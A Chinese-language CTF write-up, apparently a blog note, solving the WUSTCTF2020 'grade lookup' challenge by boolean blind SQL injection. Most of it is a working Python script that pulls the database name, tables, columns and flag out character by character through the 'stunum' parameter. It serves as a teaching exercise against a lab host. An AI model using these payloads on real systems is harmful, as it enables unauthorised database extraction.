---
title: "[WUSTCTF2020]颜值成绩查询"
category: "笔记"
date: "2024-05-30T03:43:00+08:00"
slug: "buu-wustctf2020-yanzhi-chengji-chaxun"
excerpt: "考点：bool盲注。通过题目名称我们不难猜到是sql注入，尝试注入后发现，注入1的时候回显是下图 注入0的时候回显 注入2-5的时候是有会显的，但是是乱码 通过注入1 or 1=1--+，发现…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/cover-swim.webp"
cardPosition: "50% 50%"
---

## 考点：bool盲注

通过题目名称我们不难猜到是sql注入，尝试注入后发现，注入1的时候回显是下图

![](/assets/legacy/78660cfe3e33.webp)

注入0的时候回显

![](/assets/legacy/fc83b4ecb0a6.webp)

注入2-5的时候是有会显的，但是是乱码

![](/assets/legacy/c6aeffb66a64.webp)

通过注入1 or 1=1--+，发现没有报错，所以猜测是盲注类型的题目

![](/assets/legacy/680233b59123.webp)

直接上脚本

```python
import requests

target = "http://385f0412-76de-4019-bb5f-4dddc19151a4.node5.buuoj.cn:81/"

def getDataBase():          #获取数据库名
    database_name = ""
    for i in range(1,1000):     #注意是从1开始，substr函数从第一个字符开始截取
        low = 32
        high = 127
        mid = (low+high)//2
        while low < high:       #二分法
            params={
                "stunum":"0^(ascii(substr((select(database())),"+str(i)+",1))>"+str(mid)+")" #注意select(database())要用()包裹起来
            }
            r = requests.get(url=target,params=params)
            if "admin" in r.text:      #为真时说明该字符在ascii表后面一半
                low = mid+1
            else:
                high = mid
            mid = (low+high)//2
        if low <= 32 or high >= 127:    #判断结束，退出循环
            break
        database_name += chr(mid)   #将ascii码转换为字符
    print("数据库名：" + database_name)

def getTable():     #获取表名
    column_name=""
    for i in range(1,1000):
        low = 32
        high = 127
        mid = (low+high)//2
        while low<high:
            params = {
                "stunum": "0^(ascii(substr((select(group_concat(table_name))from(information_schema.tables)where(table_schema='ctf')),"+str(i)+",1))>"+str(mid)+")"
            }
            r = requests.get(url=target,params=params)
            if "admin" in r.text:
                low = mid + 1
            else:
                high = mid
            mid = (low+high)//2
        if low <= 32 or high >= 127:
            break
        column_name += chr(mid)
    print("表名为："+column_name)

def getColumn():        #获取列名
    column_name = ""
    for i in range(1,250):
        low = 32
        high = 127
        mid = (low+high)//2
        while low < high:
            params = {
                "stunum": "0^(ascii(substr((select(group_concat(column_name))from(information_schema.columns)where(table_name='flag')),"+str(i)+",1))>"+str(mid)+")"
            }
            r = requests.get(url=target, params=params)
            if 'admin' in r.text:
                low = mid + 1
            else:
                high = mid
            mid = (low + high) // 2
        if low <= 32 or high >= 127:
            break
        column_name += chr(mid)
    print("列名为：" + column_name)

def getFlag():
    flag = ""
    for i in range(1,1000):
        low = 32
        high = 127
        mid = (low+high)//2
        while low < high:
            params = {
                "stunum" : "0^(ascii(substr((select(group_concat(value))from(flag)),"+str(i)+",1))>"+str(mid)+")"
            }
            r = requests.get(url=target, params=params)
            if 'admin' in r.text:
                low = mid + 1
            else:
                high = mid
            mid = (low+high)//2
        if low <= 32 or high >= 127:
            break
        flag += chr(mid)
    print("flag:" + flag)

getDataBase()
getTable()
getColumn()
getFlag()
```

![](/assets/legacy/f68c4ea6ebf1.webp)

得到flag
